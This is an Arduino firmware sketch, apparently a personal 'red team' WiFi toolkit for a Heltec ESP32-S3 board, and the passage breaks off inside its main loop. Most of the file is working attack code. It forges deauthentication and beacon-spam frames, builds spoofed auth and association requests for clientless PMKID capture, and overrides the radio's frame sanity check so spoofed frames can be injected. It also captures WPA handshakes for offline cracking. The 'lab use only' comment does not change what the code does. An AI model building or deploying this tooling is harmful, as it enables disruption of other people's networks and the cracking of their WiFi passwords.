/*
 * HeltecV4_RedTeam  —  v0.3
 * WiFi scanner / 802.11 sniffer + PCAP / handshake+PMKID hunter / deauth /
 * beacon spam / privacy auditor, for the Heltec WiFi LoRa 32 V4 (ESP32-S3R2).
 * One-button UI (PROG / GPIO0) + status LED (GPIO35).
 *
 * v0.3 adds:
 *   - Privacy Audit: RX-only probe-request leak scanner (see PrivacyAudit.h)
 *   - Power Off: deep-sleep/hibernate, wake on PROG (see PowerOff.h)
 *   - Clientless PMKID: associate to the target ourselves to solicit EAPOL M1,
 *     so PMKID capture no longer depends on a client reconnecting.
 *
 * NOTE: the ESP32-S3 radio is 2.4 GHz ONLY. 5 GHz APs/hotspots are invisible to
 * scan, sniff and capture. If your phone hotspot won't show up, force it to
 * 2.4 GHz (iPhone: "Maximize Compatibility" ON; Android: AP Band = 2.4 GHz).
 *
 * Button:  1 tap = down/next   2 taps = up/prev   3 taps = back   hold = select
 *
 * Status LED meanings:
 *   slow heartbeat ... idle / menu
 *   flicker ......... sniffing (blinks with captured traffic)
 *   quick flash ..... handshake/EAPOL frame grabbed (HS mode)
 *   fast blink ...... transmitting (deauth / beacon spam)
 *   solid on ........ download AP is up
 *
 * PCAPs save to LittleFS; pull them via the Download menu (WiFi AP + web page).
 * Run captures through hcxpcapngtool/hashcat offline for PMKID/handshakes.
 *
 * LAB USE ONLY. Deauth and beacon spam are disruptive and illegal against
 * networks/airspace you do not own or are not authorized to test.
 *
 * Arduino IDE: install "Heltec ESP32 Series Dev-Boards" + "esp32 by Espressif"
 * cores and the "U8g2" library. Board: Heltec WiFi LoRa 32(V4), USB CDC On
 * Boot: Enabled, Flash 16MB, PSRAM enabled. Flash: hold PROG, tap RST, release.
 */

#include <Arduino.h>
#include <Wire.h>
#include <U8g2lib.h>
#include <LittleFS.h>
#include <WiFi.h>
#include <WebServer.h>
#include "esp_wifi.h"
#include <sys/time.h>
#include "ButtonGestures.h"

// ---- Deauth/inject sanity-check override ------------------------------------
// This check blocks forging 802.11 frames with a spoofed source MAC (deauth +
// beacon spam). On esp32 core 2.x the symbol is weak and this stub disables it.
// On core 3.x the symbol is strong, so redefining it breaks linking ("multiple
// definition") — we compile the override ONLY on 2.x. On 3.x the sketch builds
// and scan/sniff/PCAP/handshake-capture all work, but active deauth/beacon
// injection is blocked by the stack until you move to core 2.x (see chat).
#include "esp_arduino_version.h"
#if ESP_ARDUINO_VERSION < ESP_ARDUINO_VERSION_VAL(3, 0, 0)
extern "C" int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c) { return 0; }
#endif

// ---- Pins ------------------------------------------------------------------
#ifdef SDA_OLED
  #define PIN_SDA SDA_OLED
  #define PIN_SCL SCL_OLED
  #define PIN_RST RST_OLED
  #define PIN_VEXT Vext
#else
  #define PIN_SDA 17          // VERIFY against V4 pinout if screen is blank
  #define PIN_SCL 18
  #define PIN_RST 21
  #define PIN_VEXT 36
#endif
#ifdef LED
  #define PIN_LED LED
#else
  #define PIN_LED 35          // white LED on the plain V4
#endif
#define PIN_BTN 0             // PROG button

// New v0.3 modules — included AFTER the pin defines above so their #ifndef
// fallbacks pick up our real pins.
#include "PrivacyAudit.h"     // RX-only probe-request leak scanner
#include "PowerOff.h"         // deep-sleep / hibernate, wake on PROG
#include "Guardian.h"         // RX-only WIDS watchdog (deauth/evil-twin/karma)

U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, PIN_RST);
ButtonGestures btn(PIN_BTN);

// ---- App state -------------------------------------------------------------
// Screen / CapMode / ApInfo / PktItem types are defined in ButtonGestures.h
Screen screen = MENU;

const char* MENU_ITEMS[] = {
  "Scan APs", "Sniff + PCAP", "Handshake/PMKID", "Deauth", "Beacon Spam",
  "Privacy Audit", "Guardian", "Download PCAPs", "Wipe PCAPs", "About", "Power Off"
};
const int MENU_N = sizeof(MENU_ITEMS) / sizeof(MENU_ITEMS[0]);
int menuSel = 0, menuTop = 0;

// scan results
#define MAX_APS 32
ApInfo aps[MAX_APS];
int apCount = 0, apSel = 0, apTop = 0;

// capture
CapMode capMode = CAP_RAW;
volatile uint32_t pktCount = 0, dropCount = 0, eapolCount = 0, pmkidCount = 0;
volatile uint8_t hsMsgs = 0;   // bitmask: bit0=M1 bit1=M2 bit2=M3 bit3=M4
// Crackable once we have M2 plus M1 or M3 (or a PMKID).
#define HS_GOT (((hsMsgs & 0x02) && (hsMsgs & 0x05)) || pmkidCount >= 1)
volatile uint32_t ledEventUntil = 0, lastPktFlash = 0;
bool capturing = false;
File pcapFile;
QueueHandle_t pktQueue = nullptr;
uint8_t sniffChan = 1, lockChan = 1;
uint32_t lastHop = 0, lastDraw = 0, lastHsDeauth = 0;
bool hsForceDeauth = true;   // pulse deauth in HS mode to force reconnects
bool hsSaved = false;        // true once a crackable handshake has been captured + saved
uint32_t gotAtMs = 0;        // when HS_GOT first went true (grace timer for auto-stop)
// Clientless PMKID association attack: we associate to the target ourselves so
// the AP emits EAPOL M1 (which carries the PMKID on APs that support it) — no
// client needed. Injection-gated exactly like deauth (core 2.x / patched lib).
bool     hsAssocPmkid = true;   // run the association attack alongside deauth in HS mode
uint8_t  staMac[6] = {0};       // our STA MAC (frames use it so the AP ACKs its replies)
uint8_t  assocStep = 0;         // 0 = send auth next, 1 = send assoc-req next
uint32_t lastHsAssoc = 0;

// deauth
uint32_t lastDeauth = 0, deauthSent = 0;

// beacon spam
const char* SPAM_SSIDS[] = {
  "FBI Surveillance Van", "Pretty Fly for a WiFi", "Mom Click Here",
  "It Hurts When IP", "Loading...", "Ted from Accounting",
  "Hide Yo Kids Hide Yo WiFi", "Drop it like its Hotspot"
};
const int SPAM_N = sizeof(SPAM_SSIDS) / sizeof(SPAM_SSIDS[0]);
uint8_t beaconBuf[128];
uint16_t beaconSeq = 0;
uint32_t beaconSent = 0, lastBeacon = 0;
uint8_t beaconChan = 1;

// download mode
WebServer server(80);
bool apUp = false;

// ---------------------------------------------------------------------------
// PCAP (LINKTYPE_IEEE802_11 = 105)
struct __attribute__((packed)) PcapGlobalHdr {
  uint32_t magic = 0xa1b2c3d4; uint16_t vmaj = 2, vmin = 4;
  int32_t thiszone = 0; uint32_t sigfigs = 0, snaplen = 65535, network = 105;
};
struct __attribute__((packed)) PcapRecHdr { uint32_t ts_sec, ts_usec, incl_len, orig_len; };

// Identify EAPOL-Key handshake messages (M1..M4) from the Key Information field,
// so we can tell a crackable capture from random EAPOL noise.
void scanHandshake(const uint8_t* p, uint16_t len) {
  for (int i = 0; i + 9 < len; i++) {
    if (p[i] == 0x88 && p[i + 1] == 0x8E && p[i + 3] == 0x03) {   // EAPOL-Key (802.1X type 3)
      eapolCount++;
      ledEventUntil = millis() + 150;
      uint16_t ki = (p[i + 7] << 8) | p[i + 8];                  // Key Information (big-endian)
      bool mic = ki & 0x0100, ack = ki & 0x0080, inst = ki & 0x0040, sec = ki & 0x0200;
      if (ack && !mic) {
        hsMsgs |= 0x01;                                          // M1
        // A real PMKID is a KDE inside M1 key data: DD <len> 00 0F AC 04 <16B>.
        for (int j = i + 9; j + 5 < len; j++)
          if (p[j] == 0xDD && p[j + 2] == 0x00 && p[j + 3] == 0x0F && p[j + 4] == 0xAC && p[j + 5] == 0x04) {
            pmkidCount++; break;
          }
      }
      else if (mic && !ack && !sec)    hsMsgs |= 0x02;           // M2
      else if (mic && ack && inst)     hsMsgs |= 0x04;           // M3
      else if (mic && !ack && sec)     hsMsgs |= 0x08;           // M4
      break;
    }
  }
}

void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!capturing) return;
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  uint16_t len = p->rx_ctrl.sig_len;
  if (!len) return;
  if (capMode == CAP_HS) scanHandshake(p->payload, len);
  PktItem it;
  it.data = (uint8_t*)malloc(len);
  if (!it.data) { dropCount++; return; }
  memcpy(it.data, p->payload, len);
  it.len = len;
  struct timeval tv; gettimeofday(&tv, nullptr);
  it.sec = tv.tv_sec; it.usec = tv.tv_usec;
  if (xQueueSend(pktQueue, &it, 0) != pdTRUE) { free(it.data); dropCount++; }
  else pktCount++;
}

void startCapture(CapMode m, uint8_t ch) {
  capMode = m;
  if (!pktQueue) pktQueue = xQueueCreate(64, sizeof(PktItem));
  char path[40];
  snprintf(path, sizeof(path), "/%s_%lu.pcap", m == CAP_HS ? "hs" : "cap", (unsigned long)millis());
  pcapFile = LittleFS.open(path, FILE_WRITE);
  if (pcapFile) { PcapGlobalHdr gh; pcapFile.write((uint8_t*)&gh, sizeof(gh)); }
  pktCount = dropCount = eapolCount = pmkidCount = 0; hsMsgs = 0;
  hsSaved = false; gotAtMs = 0;
  assocStep = 0; lastHsAssoc = 0;
  sniffChan = lockChan = ch;
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  esp_wifi_get_mac(WIFI_IF_STA, staMac);   // source MAC for the clientless PMKID frames
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  capturing = true;
}

void flushPcap() {
  if (!pktQueue) return;
  PktItem it; bool wrote = false;
  while (xQueueReceive(pktQueue, &it, 0) == pdTRUE) {
    if (pcapFile) {
      PcapRecHdr rh { it.sec, it.usec, it.len, it.len };
      pcapFile.write((uint8_t*)&rh, sizeof(rh));
      pcapFile.write(it.data, it.len);
    }
    free(it.data); wrote = true;
  }
  if (wrote) lastPktFlash = millis();
}

void stopCapture() {
  capturing = false;
  esp_wifi_set_promiscuous(false);
  flushPcap();
  if (pcapFile) { pcapFile.flush(); pcapFile.close(); }
}

// ---------------------------------------------------------------------------
void doScan() {
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  int n = WiFi.scanNetworks(false, true);
  apCount = min(n, MAX_APS);
  for (int i = 0; i < apCount; i++) {
    String raw = WiFi.SSID(i), s = "";                 // strip non-ASCII so the OLED font renders clean
    for (size_t k = 0; k < raw.length(); k++) { char ch = raw[k]; if (ch >= 0x20 && ch <= 0x7E) s += ch; }
    aps[i].ssid = s;
    aps[i].rssi = WiFi.RSSI(i); aps[i].ch = WiFi.channel(i);
    memcpy(aps[i].bssid, WiFi.BSSID(i), 6);
  }
  apSel = apTop = 0;
  WiFi.scanDelete();
}

// ---------------------------------------------------------------------------
// Deauth: broadcast deauth spoofing a target AP's BSSID on its channel.
uint8_t deauthPkt[26] = {
  0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0,0,0,0,0,0, 0,0,0,0,0,0, 0x00, 0x00, 0x07, 0x00 };

void sendDeauth(const ApInfo& ap, int bursts) {
  memcpy(&deauthPkt[10], ap.bssid, 6);
  memcpy(&deauthPkt[16], ap.bssid, 6);
  esp_wifi_set_channel(ap.ch, WIFI_SECOND_CHAN_NONE);
  for (int i = 0; i < bursts; i++) { esp_wifi_80211_tx(WIFI_IF_STA, deauthPkt, sizeof(deauthPkt), false); deauthSent++; }
}

// ---------------------------------------------------------------------------
// Clientless PMKID: fake an association to the target so it sends EAPOL M1.
// Two steps, fired on a timer: (1) open-system auth request, then (2) an
// association request carrying a standard WPA2-PSK/CCMP RSN IE. The AP replies
// with M1 (unicast to staMac); the sniffer catches it and scanHandshake() pulls
// the PMKID KDE out. Source MAC = our real STA MAC so the hardware ACKs the AP,
// which keeps many APs willing to proceed. Injection-gated like deauth: no-op
// until the libnet80211 patch / core 2.x. Success is AP-dependent (many home
// APs omit the PMKID entirely — then fall back to the deauth+handshake path).
void sendAuthReq(const ApInfo& ap) {
  uint8_t f[30]; int i = 0;
  f[i++] = 0xB0; f[i++] = 0x00; f[i++] = 0x00; f[i++] = 0x00;   // FC: auth + duration
  memcpy(&f[i], ap.bssid, 6); i += 6;                           // A1 = AP
  memcpy(&f[i], staMac,   6); i += 6;                           // A2 = us
  memcpy(&f[i], ap.bssid, 6); i += 6;                           // A3 = BSSID
  f[i++] = 0x00; f[i++] = 0x00;                                 // seq ctrl
  f[i++] = 0x00; f[i++] = 0x00;                                 // auth algorithm = open system
  f[i++] = 0x01; f[i++] = 0x00;                                 // auth transaction seq = 1
  f[i++] = 0x00; f[i++] = 0x00;                                 // status = 0
  esp_wifi_80211_tx(WIFI_IF_STA, f, i, false);
}

void sendAssocReq(const ApInfo& ap) {
  uint8_t f[128]; int i = 0;
  f[i++] = 0x00; f[i++] = 0x00; f[i++] = 0x00; f[i++] = 0x00;   // FC: assoc request + duration
  memcpy(&f[i], ap.bssid, 6); i += 6;                           // A1 = AP
  memcpy(&f[i], staMac,   6); i += 6;                           // A2 = us
  memcpy(&f[i], ap.bssid, 6); i += 6;                           // A3 = BSSID
  f[i++] = 0x10; f[i++] = 0x00;                                 // seq ctrl
  f[i++] = 0x31; f[i++] = 0x04;                                 // capability info (ESS+privacy+short slot)
  f[i++] = 0x0a; f[i++] = 0x00;                                 // listen interval
  uint8_t slen = ap.ssid.length(); if (slen > 32) slen = 32;    // SSID element
  f[i++] = 0x00; f[i++] = slen; memcpy(&f[i], ap.ssid.c_str(), slen); i += slen;
  f[i++] = 0x01; f[i++] = 0x08;                                 // supported rates
  f[i++] = 0x82; f[i++] = 0x84; f[i++] = 0x8b; f[i++] = 0x96;
  f[i++] = 0x24; f[i++] = 0x30; f[i++] = 0x48; f[i++] = 0x6c;
  const uint8_t rsn[] = {                                       // RSN IE: WPA2-PSK / CCMP
    0x30, 0x14, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x04,
    0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02, 0x00, 0x00 };
  memcpy(&f[i], rsn, sizeof(rsn)); i += sizeof(rsn);
  esp_wifi_80211_tx(WIFI_IF_STA, f, i, false);
}

// ---------------------------------------------------------------------------
// Beacon spam: broadcast beacons with random BSSIDs across a fake SSID list.
void sendBeacon(const char* ssid, uint8_t ch) {
  uint8_t slen = strlen(ssid); if (slen > 32) slen = 32;
  int i = 0;
  beaconBuf[i++] = 0x80; beaconBuf[i++] = 0x00; beaconBuf[i++] = 0x00; beaconBuf[i++] = 0x00;
  for (int j = 0; j < 6; j++) beaconBuf[i++] = 0xFF;           // dest broadcast
  uint8_t mac[6] = { 0x02, (uint8_t)random(256), (uint8_t)random(256),
                     (uint8_t)random(256), (uint8_t)random(256), (uint8_t)random(256) };
  for (int j = 0; j < 6; j++) beaconBuf[i++] = mac[j];         // src
  for (int j = 0; j < 6; j++) beaconBuf[i++] = mac[j];         // bssid
  beaconBuf[i++] = (beaconSeq << 4) & 0xFF; beaconBuf[i++] = (beaconSeq >> 4) & 0xFF; beaconSeq++;
  for (int j = 0; j < 8; j++) beaconBuf[i++] = 0x00;           // timestamp
  beaconBuf[i++] = 0x64; beaconBuf[i++] = 0x00;                // beacon interval
  beaconBuf[i++] = 0x01; beaconBuf[i++] = 0x04;                // capability
  beaconBuf[i++] = 0x00; beaconBuf[i++] = slen;                // SSID tag
  memcpy(&beaconBuf[i], ssid, slen); i += slen;
  beaconBuf[i++] = 0x01; beaconBuf[i++] = 0x08;                // supported rates
  beaconBuf[i++] = 0x82; beaconBuf[i++] = 0x84; beaconBuf[i++] = 0x8b; beaconBuf[i++] = 0x96;
  beaconBuf[i++] = 0x24; beaconBuf[i++] = 0x30; beaconBuf[i++] = 0x48; beaconBuf[i++] = 0x6c;
  beaconBuf[i++] = 0x03; beaconBuf[i++] = 0x01; beaconBuf[i++] = ch;   // DS param (channel)
  esp_wifi_80211_tx(WIFI_IF_STA, beaconBuf, i, false);
  beaconSent++;
}

void startBeacon() { WiFi.mode(WIFI_STA); WiFi.disconnect(); beaconSent = 0; beaconChan = 1; }

// ---------------------------------------------------------------------------
// Delete every *.pcap on LittleFS. Returns how many were removed.
int wipeAllPcaps() {
  String names[40]; int cnt = 0;
  File root = LittleFS.open("/");
  for (File f = root.openNextFile(); f && cnt < 40; f = root.openNextFile()) {
    String nm = String(f.name());
    if (nm.endsWith(".pcap")) names[cnt++] = nm;
  }
  int removed = 0;
  for (int i = 0; i < cnt; i++) {
    String p = names[i]; if (!p.startsWith("/")) p = "/" + p;
    if (LittleFS.remove(p)) removed++;
  }
  return removed;
}

// Download mode: SoftAP + tiny web file browser
void handleRoot() {
  String h = "<h2>MadHatter &mdash; captures</h2><ul>";
  File root = LittleFS.open("/");
  for (File f = root.openNextFile(); f; f = root.openNextFile()) {
    String nm = String(f.name());
    h += "<li><a href='/dl?f=" + nm + "'>" + nm + "</a> (" + String(f.size()) + " B) "
         "<a href='/rm?f=" + nm + "'>[delete]</a></li>";
  }
  h += "</ul><p><a href='/wipe'>Delete ALL captures</a></p>";
  server.send(200, "text/html", h);
}
void handleRm() {
  String f = "/" + server.arg("f"); f.replace("//", "/");
  LittleFS.remove(f);
  server.sendHeader("Location", "/"); server.send(303);
}
void handleWipe() {
  wipeAllPcaps();
  server.sendHeader("Location", "/"); server.send(303);
}
void handleDl() {
  String f = "/" + server.arg("f"); f.replace("//", "/");
  File file = LittleFS.open(f, FILE_READ);
  if (!file) { server.send(404, "text/plain", "not found"); return; }
  server.sendHeader("Content-Disposition", "attachment; filename=" + server.arg("f"));
  server.streamFile(file, "application/vnd.tcpdump.pcap");
  file.close();
}
void startDownload() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_AP);
  WiFi.softAP("MadHatter", "madhatter");
  delay(200);
  server.on("/", handleRoot); server.on("/dl", handleDl);
  server.on("/rm", handleRm); server.on("/wipe", handleWipe);
  server.begin(); apUp = true;
}
void stopDownload() { if (apUp) { server.stop(); WiFi.softAPdisconnect(true); apUp = false; } }

// ---------------------------------------------------------------------------
// Boot splash: a clean pixel bunny hops in, then a centered title.
const uint16_t BUNNY[14] = {
  0b000110011000,   // ears
  0b000110011000,
  0b000110011000,
  0b000110011000,
  0b000110011000,
  0b001111111100,   // head
  0b011111111110,
  0b011011110110,   // eyes
  0b011111111110,
  0b001111111100,
  0b011111111110,   // body
  0b111111111111,
  0b111111111111,
  0b011111111110,
};
void drawSprite(const uint16_t* g, int rows, int cols, int ox, int oy, int S) {
  for (int r = 0; r < rows; r++) for (int c = 0; c < cols; c++)
    if ((g[r] >> (cols - 1 - c)) & 1) u8g2.drawBox(ox + c * S, oy + r * S, S, S);
}
void bootSplash() {
  const int S = 3, COLS = 12, ROWS = 14;
  const int ox = (128 - COLS * S) / 2, baseY = 18;     // horizontally centered
  const int seq[] = { 0,-6,-13,-17,-13,-6,0, -4,-9,-4,0, 0 };  // gentle hop-in that settles
  for (unsigned i = 0; i < sizeof(seq) / sizeof(seq[0]); i++) {
    u8g2.clearBuffer();
    drawSprite(BUNNY, ROWS, COLS, ox, baseY + seq[i], S);
    u8g2.sendBuffer();
    delay(45);
  }
  delay(250);
  u8g2.setFont(u8g2_font_profont22_tf);
  int w = u8g2.getStrWidth("MadHatter");
  for (int x = 0; x <= 132; x += 8) {                  // centered title, clean scanline reveal
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_profont22_tf);
    u8g2.drawStr((128 - w) / 2, 30, "MadHatter");
    u8g2.setFont(u8g2_font_profont11_tf);
    u8g2.drawStr((128 - u8g2.getStrWidth("V4")) / 2, 48, "V4");
    u8g2.setDrawColor(0); u8g2.drawBox(x, 0, 132 - x, 64); u8g2.setDrawColor(1);
    u8g2.sendBuffer(); delay(25);
  }
  delay(900);
}

// ---------------------------------------------------------------------------
void drawList(const char* title, int sel, int top) {
  u8g2.setFont(u8g2_font_6x10_tf);
  u8g2.drawStr(0, 9, title);
  u8g2.drawHLine(0, 11, 128);
  for (int i = 0; i < 5 && top + i < apCount; i++) {
    int idx = top + i, yy = 20 + i * 9;
    if (idx == sel) { u8g2.drawBox(0, yy - 8, 128, 9); u8g2.setDrawColor(0); }
    const char* s = aps[idx].ssid.length() ? aps[idx].ssid.c_str() : "<hidden>";
    char line[26]; snprintf(line, sizeof(line), "%-15.15s c%d", s, aps[idx].ch);
    u8g2.drawStr(1, yy, line);
    if (idx == sel) u8g2.setDrawColor(1);
  }
}

void draw() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tf);
  switch (screen) {
    case MENU:
      u8g2.drawStr(0, 9, "== MadHatter ==");
      for (int i = 0; i < 5 && menuTop + i < MENU_N; i++) {
        int idx = menuTop + i, yy = 21 + i * 9;
        if (idx == menuSel) u8g2.drawStr(0, yy, ">");
        u8g2.drawStr(10, yy, MENU_ITEMS[idx]);
      }
      break;
    case SCAN:        { char t[22]; snprintf(t, sizeof(t), "APs: %d", apCount); drawList(t, apSel, apTop); } break;
    case HS_PICK:     drawList("Handshake: pick AP", apSel, apTop); break;
    case PICK_DEAUTH: drawList("Deauth: pick AP", apSel, apTop); break;
    case SNIFF: {
      u8g2.drawStr(0, 9, "SNIFFING (all ch)");
      char a[22], b[22];
      snprintf(a, sizeof(a), "ch:%d pkts:%lu", sniffChan, (unsigned long)pktCount);
      snprintf(b, sizeof(b), "dropped:%lu", (unsigned long)dropCount);
      u8g2.drawStr(0, 26, a); u8g2.drawStr(0, 38, b); u8g2.drawStr(0, 60, "3taps=stop+save");
      break; }
    case HANDSHAKE: {
      u8g2.drawStr(0, 9, "HS/PMKID HUNT");
      char a[22], b[22], c[22];
      snprintf(a, sizeof(a), "%.14s", aps[apSel].ssid.c_str());
      snprintf(b, sizeof(b), "ch:%d EAPOL:%lu", lockChan, (unsigned long)eapolCount);
      char ms[6]; int mi = 0;
      for (int k = 0; k < 4; k++) if (hsMsgs & (1 << k)) ms[mi++] = '1' + k;
      ms[mi] = 0;
      snprintf(c, sizeof(c), "M:%s PMKID:%lu", mi ? ms : "-", (unsigned long)pmkidCount);
      u8g2.drawStr(0, 24, a); u8g2.drawStr(0, 36, b); u8g2.drawStr(0, 48, c);
      u8g2.drawStr(0, 60, hsSaved ? "SAVED!  3taps=menu" : (HS_GOT ? "GOT IT!  3taps=stop" : "assoc+deauth 3tap=x"));
      break; }
    case DEAUTH: {
      u8g2.drawStr(0, 9, "DEAUTHING");
      u8g2.drawStr(0, 26, aps[apSel].ssid.c_str());
      char s[22]; snprintf(s, sizeof(s), "frames:%lu", (unsigned long)deauthSent);
      u8g2.drawStr(0, 40, s); u8g2.drawStr(0, 60, "3taps=stop");
      break; }
    case BEACONSPAM: {
      u8g2.drawStr(0, 9, "BEACON SPAM");
      char a[22], b[22];
      snprintf(a, sizeof(a), "SSIDs:%d ch:%d", SPAM_N, beaconChan);
      snprintf(b, sizeof(b), "sent:%lu", (unsigned long)beaconSent);
      u8g2.drawStr(0, 26, a); u8g2.drawStr(0, 38, b); u8g2.drawStr(0, 60, "3taps=stop");
      break; }
    case PRIVACY:
      PrivacyAudit::draw(u8g2);   // module owns its own layout/fonts
      break;
    case GUARD:
      Guardian::draw(u8g2);       // module owns its own layout/fonts
      break;
    case DOWNLOAD: {
      u8g2.drawStr(0, 9, "DOWNLOAD");
      u8g2.drawStr(0, 22, "1 Join WiFi:");
      u8g2.drawStr(0, 32, "  MadHatter");
      u8g2.drawStr(0, 44, "2 pw: madhatter");
      String ip = WiFi.softAPIP().toString();
      char b[26]; snprintf(b, sizeof(b), "3 http://%s", ip.c_str());
      u8g2.setFont(u8g2_font_5x7_tf);
      u8g2.drawStr(0, 55, b);
      u8g2.drawStr(0, 63, "3taps=stop");
      break; }
    case WIPE:
      u8g2.drawStr(0, 9, "WIPE ALL PCAPS?");
      u8g2.drawStr(0, 26, "Deletes every");
      u8g2.drawStr(0, 38, "capture on flash");
      u8g2.drawStr(0, 60, "hold=YES  3taps=no");
      break;
    case ABOUT:
      u8g2.setFont(u8g2_font_5x7_tf);
      u8g2.drawStr(0, 8,  "LED: heartbeat=idle");
      u8g2.drawStr(0, 16, "flicker=sniff");
      u8g2.drawStr(0, 24, "flash=handshake hit");
      u8g2.drawStr(0, 32, "fast=TX (deauth/spam)");
      u8g2.drawStr(0, 40, "solid=download AP");
      u8g2.drawStr(0, 56, "3taps=back");
      break;
  }
  u8g2.sendBuffer();
}

// ---------------------------------------------------------------------------
void ledService() {
  uint32_t now = millis();
  bool on = false;
  switch (screen) {
    case MENU: case SCAN: case HS_PICK: case PICK_DEAUTH: case ABOUT:
      on = (now % 2000) < 60; break;                    // slow heartbeat
    case SNIFF: case PRIVACY:
      on = (now - lastPktFlash) < 30 || (now % 1500) < 40; break;  // RX: flicker w/ traffic
    case GUARD:
      on = Guardian::ledOn(); break;                               // fast on alert, else RX flicker
    case HANDSHAKE:
      on = (now < ledEventUntil) ? true : ((now % 1000) < 40); break;
    case DEAUTH: case BEACONSPAM:
      on = (now % 120) < 60; break;                     // fast blink = TX
    case DOWNLOAD:
      on = true; break;                                 // solid
  }
  digitalWrite(PIN_LED, on ? HIGH : LOW);
}

// ---------------------------------------------------------------------------
void listNav(int& sel, int& top) {              // shared up/down for AP lists
  // caller handles the event switch; this is unused helper kept minimal
}

void handleInput(ButtonEvent e) {
  if (e == BTN_NONE) return;
  switch (screen) {
    case MENU:
      if (e == BTN_TAP1) { menuSel = (menuSel + 1) % MENU_N; if (menuSel >= menuTop + 5) menuTop++; if (menuSel == 0) menuTop = 0; }
      else if (e == BTN_TAP2) { menuSel = (menuSel - 1 + MENU_N) % MENU_N; if (menuSel < menuTop) menuTop--; if (menuSel == MENU_N - 1) menuTop = max(0, MENU_N - 5); }
      else if (e == BTN_HOLD) {
        switch (menuSel) {
          case 0: screen = SCAN; doScan(); break;
          case 1: screen = SNIFF; startCapture(CAP_RAW, 1); break;
          case 2: doScan(); screen = HS_PICK; break;
          case 3: doScan(); screen = PICK_DEAUTH; break;
          case 4: screen = BEACONSPAM; startBeacon(); break;
          case 5: screen = PRIVACY; PrivacyAudit::enter(); break;
          case 6: screen = GUARD; Guardian::enter(); break;
          case 7: screen = DOWNLOAD; startDownload(); break;
          case 8: screen = WIPE; break;
          case 9: screen = ABOUT; break;
          case 10: PowerOff::sleep(u8g2); break;   // deep sleep; wakes on PROG
        }
      }
      break;
    case SCAN:
      if (e == BTN_TAP1 && apSel < apCount - 1) { apSel++; if (apSel >= apTop + 5) apTop++; }
      else if (e == BTN_TAP2 && apSel > 0) { apSel--; if (apSel < apTop) apTop--; }
      else if (e == BTN_TAP3) screen = MENU;
      break;
    case HS_PICK:
      if (e == BTN_TAP1 && apSel < apCount - 1) { apSel++; if (apSel >= apTop + 5) apTop++; }
      else if (e == BTN_TAP2 && apSel > 0) { apSel--; if (apSel < apTop) apTop--; }
      else if (e == BTN_TAP3) screen = MENU;
      else if (e == BTN_HOLD && apCount) { screen = HANDSHAKE; startCapture(CAP_HS, aps[apSel].ch); }
      break;
    case PICK_DEAUTH:
      if (e == BTN_TAP1 && apSel < apCount - 1) { apSel++; if (apSel >= apTop + 5) apTop++; }
      else if (e == BTN_TAP2 && apSel > 0) { apSel--; if (apSel < apTop) apTop--; }
      else if (e == BTN_TAP3) screen = MENU;
      else if (e == BTN_HOLD && apCount) { deauthSent = 0; screen = DEAUTH; }
      break;
    case PRIVACY:
      if (e == BTN_TAP1) PrivacyAudit::onTap1();            // scroll down
      else if (e == BTN_TAP2) PrivacyAudit::onTap2();       // scroll up
      else if (e == BTN_TAP3) { PrivacyAudit::exit_(); screen = MENU; }
      break;
    case GUARD:
      if (e == BTN_TAP1) Guardian::onTap1();                // scroll down
      else if (e == BTN_TAP2) Guardian::onTap2();           // scroll up
      else if (e == BTN_HOLD) Guardian::onHold();           // enter fox-hunt on selected alert
      else if (e == BTN_TAP3) { if (!Guardian::onTap3()) { Guardian::exit_(); screen = MENU; } }
      break;
    case SNIFF:      if (e == BTN_TAP3) { stopCapture(); screen = MENU; } break;
    case HANDSHAKE:  if (e == BTN_TAP3) { if (capturing) stopCapture(); screen = MENU; } break;
    case DEAUTH:     if (e == BTN_TAP3) screen = MENU; break;
    case BEACONSPAM: if (e == BTN_TAP3) screen = MENU; break;
    case DOWNLOAD:   if (e == BTN_TAP3) { stopDownload(); screen = MENU; } break;
    case WIPE:
      if (e == BTN_HOLD) { wipeAllPcaps(); screen = MENU; }
      else if (e == BTN_TAP3) screen = MENU;
      break;
    case ABOUT:      if (e == BTN_TAP3) screen = MENU; break;
  }
}

// ---------------------------------------------------------------------------
void setup() {
  Serial.begin(115200);
  pinMode(PIN_LED, OUTPUT); digitalWrite(PIN_LED, LOW);
  pinMode(PIN_VEXT, OUTPUT); digitalWrite(PIN_VEXT, LOW); delay(50);  // OLED power on (active low)
  Wire.begin(PIN_SDA, PIN_SCL);
  u8g2.setI2CAddress(0x3C << 1);
  u8g2.begin();
  btn.begin();
  if (!LittleFS.begin(true)) Serial.println("LittleFS mount failed");
  bootSplash();
  draw();
}

void loop() {
  handleInput(btn.poll());

  if (screen == SNIFF) {
    flushPcap();
    if (millis() - lastHop > 300) { lastHop = millis(); sniffChan = (sniffChan % 13) + 1; esp_wifi_set_channel(sniffChan, WIFI_SECOND_CHAN_NONE); }
  }
  if (screen == HANDSHAKE) {
    flushPcap();
    // Deauth-to-capture rhythm: knock clients off, then PAUSE long enough for them
    // to reconnect and finish the 4-way handshake before hitting them again. Stop
    // deauthing once we've grabbed a full handshake (or a PMKID) so we don't keep
    // kicking the client before it can complete. Channel is locked in startCapture();
    // only re-assert it right after a pulse (deauth briefly touches the channel).
    if (hsForceDeauth && !HS_GOT && millis() - lastHsDeauth > 4000) {
      lastHsDeauth = millis();
      sendDeauth(aps[apSel], 4);                                     // no-op until lib patch
      esp_wifi_set_channel(lockChan, WIFI_SECOND_CHAN_NONE);
    }
    // Clientless PMKID: alternate auth-req / assoc-req at a brisk cadence to make
    // the AP emit M1 without waiting on a real client. Also injection-gated.
    if (hsAssocPmkid && !HS_GOT && millis() - lastHsAssoc > 600) {
